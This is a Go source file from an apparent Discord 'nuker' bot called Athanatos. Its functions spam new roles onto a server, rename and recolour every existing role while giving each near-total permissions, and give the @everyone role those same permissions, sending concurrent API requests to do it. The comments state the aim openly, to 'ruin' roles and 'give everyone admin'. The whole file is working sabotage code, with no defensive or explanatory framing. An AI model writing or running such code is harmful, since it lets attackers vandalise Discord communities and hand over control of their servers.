package creating

import (
	"Athanatos/core/env_helper"
	"Athanatos/core/requests"
	"Athanatos/core/utils"
	"encoding/json"
	"math/rand"
	"strconv"
	"sync"
	"time"

	"github.com/bwmarrin/discordgo"
)

func randomInt(min, max int) int {
	rand.Seed(time.Now().UnixNano())
	return rand.Intn(max-min+1) + min
}

func RolesSpam(s *discordgo.Session, m *discordgo.MessageCreate) {
	ROLE_NAME := env_helper.Env.ROLE_NAME

	dataMap := map[string]interface{}{"name": string(ROLE_NAME), "type": "0", "color": randomInt(0, 16777215), "permissions": "8584986789675007"}
	jsonData, _ := json.Marshal(dataMap)

	requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/roles", "POST", jsonData)
}

// Gets all of the existing roles and sprays API requests to
// 1. Rename them, 2. Recolour them, and 3. Give them admin.
func RuinExistingRoles(s *discordgo.Session, m *discordgo.MessageCreate) {

	ROLE_NAME := env_helper.Env.ROLE_NAME
	ROLE_NAME = utils.TruncString(ROLE_NAME, 100)

	roles, _ := s.GuildRoles(m.GuildID)

	smoothed := requests.Smooth(roles)

	for _, ch := range smoothed {
		wg := new(sync.WaitGroup)
		wg.Add(len(ch))
		for _, role := range ch {
			go func(ch *discordgo.Role) {

				defer wg.Done()
				dataMap := map[string]string{
					"name":        string(ROLE_NAME),
					"type":        "0",
					"permissions": "8584986789675007",
					"color":       strconv.Itoa(rand.Intn(16777216)),
				}
				jsonData, _ := json.Marshal(dataMap)

				requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/roles/"+ch.ID, "PATCH", jsonData)

			}(role)
		}
		wg.Wait()
		time.Sleep(time.Second)
	}
}

// Tries to give everyone administrator permissions.
func GiveEveryoneAdmin(s *discordgo.Session, m *discordgo.MessageCreate) {
	dataMap := map[string]string{"permissions": "8584986789675007"}
	jsonData, _ := json.Marshal(dataMap)

	requests.Sendhttp("https://discord.com/api/v9/guilds/"+m.GuildID+"/roles/"+m.GuildID, "PATCH", jsonData)
}
